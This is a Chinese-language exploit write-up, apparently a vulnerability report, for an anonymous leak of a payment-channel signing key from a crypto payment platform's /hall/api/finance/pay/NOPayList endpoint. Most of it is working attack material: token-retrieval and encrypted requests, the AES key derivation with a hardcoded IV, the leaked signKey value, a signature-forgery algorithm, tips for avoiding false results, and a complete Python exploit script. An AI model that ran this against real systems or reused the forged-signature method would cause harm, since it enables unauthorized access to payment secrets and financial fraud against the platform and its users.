# /hall/api/finance/pay/NOPayList 匿名泄露支付渠道签名密钥

## 0) 取公开 staticToken（匿名，一句话就能拿）
GET /hall/api/gohal/getSysInfo?now=1&os_type=2 HTTP/1.1
Host: <backend>
siteCode: 1579
currency: USDT

→ 200 {"code":1,"data":{"token":"b2e3d672-9d88-47a7-81b4-9d7ffc62054f",...}}
k1 = md5(token + md5hex(token))[2:18] = 46233ef7d5e864a0（平台级常量，同一租户下所有匿名会话共用）
IV = 5421698523412578（前端硬编码）

## 请求
POST /hall/api/finance/pay/NOPayList HTTP/1.1
Host: <backend>
siteCode: 1579
currency: USDT
x-version: 9
x-data-mode: chipher
Content-Type: text/plain

base64(AES-128-CBC(key=md5(token+md5hex(token))[2:18], IV=5421698523412578, zeroPad("{}")))

## 响应（解密后，siteCode 1579 实测 5976B）
{"code":1,"msg":"返回成功","data":{
  "url":"https://<pay-domain>/pay/paysubmit/1579",
  "onlineOrderEffectiveTime":1800,
  "signKey":"fc361cdb770aebc2126cc0dac989c896",
  "channelIds":[1230566,1080570,1470562,1410562,1440562,840578],
  "realInfoRule":1,"paymentMode":0,
  "list":[
    {"channelId":"1230566","merchAgentId":941329,"merchCode":"usdtnowalletpay","channelName":"USDT-TRC20","channelCode":"TRC20","categoryId":"1560188","payCurrency":"USDT","payKind":100,"openWay":5,"walletType":"noWallet","minRechargeLimit":5,"maxRechargeLimit":1000000},
    {"channelId":"1080570","merchAgentId":941329,"merchCode":"usdtnowalletpay","channelName":"ERC20","channelCode":"ERC20", ...},
    {"channelId":"1470562","merchAgentId":1091329,"merchCode":"trxnowalletpay","channelName":"TRX","channelCode":"TRC20", ...},
    {"channelId":"1410562","merchAgentId":1031329,"merchCode":"btcnowalletpay","channelName":"比特币BTC","channelCode":"Bitcoin", ...},
    {"channelId":"1440562","merchAgentId":1061329,"merchCode":"ethnowalletpay","channelName":"以太币ETH","channelCode":"ERC20", ...},
    {"channelId":"840578","merchAgentId":1001329,"merchCode":"usdcnowalletpay","channelName":"USDC-ERC20","channelCode":"ERC20", ...}
  ]}}

## 签名伪造（前端 Hg 算法）
sign = md5( 按 key 字典序的 "k=v" 用 "&" 连接 + "&key=" + signKey )
例：{siteCode,merchantMemberNo,merchantId,time} → /pay/wallet/no/getUserInfo
（前端 component optimized-chunk-member-interaction.*.js 中 Hg 定义与 categoryData.sign_key 消费点一致，signKey 与该分包硬编码值一致）

## 判据
- k1 → 200 + 5976B code=1，data.signKey 有值 = 未授权泄露成立
- 明文/kuid → {"errorCode":41050,"code":0,"msg":"解析包异常(error : ...)"}（实测 87B）= 信封键错，不是权限门
- 不带 token 头仍返回同一结果 → 密钥为平台级常量、调用完全匿名
- body 参数（payKind/categoryId/payTypeId/paymentId）被忽略，返回固定配置
- 钱包服务侧天花板：/pay/wallet/no/getUserInfo 伪造签名后 311010「User token retrieval validation failed」/312040「Invalid user」，需真实商户成员映射

## 常见误判
- 系统代理污染：requests 未设 trust_env=False / curl 未 --noproxy '*'，会拿到代理页造出假 200。先确认响应是 base64 密文。
- 用 kuid（登录态）派生 key 去解 → 41050；该路由只认 k1。
- 只打前端域名不走真实后端域（/cocos/config_data.json base64 解出后端域）时可能 404。

## 脚本
```python
import base64,hashlib,json,requests
from Crypto.Cipher import AES
HOST="https://<backend>"; TOKEN="b2e3d672-9d88-47a7-81b4-9d7ffc62054f"
k1=hashlib.md5((TOKEN+hashlib.md5(TOKEN.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()
raw=b"{}"; raw+=b"\x00"*((16-len(raw)%16)%16)
body=base64.b64encode(AES.new(k1,AES.MODE_CBC,b"5421698523412578").encrypt(raw)).decode()
h={"siteCode":"1579","currency":"USDT","x-version":"9","x-data-mode":"chipher","Content-Type":"text/plain"}
r=requests.post(HOST+"/hall/api/finance/pay/NOPayList",headers=h,data=body,verify=False)
d=AES.new(k1,AES.MODE_CBC,b"5421698523412578").decrypt(base64.b64decode(r.text)).rstrip(b"\x00").decode()
print(json.loads(d)["data"]["signKey"])
```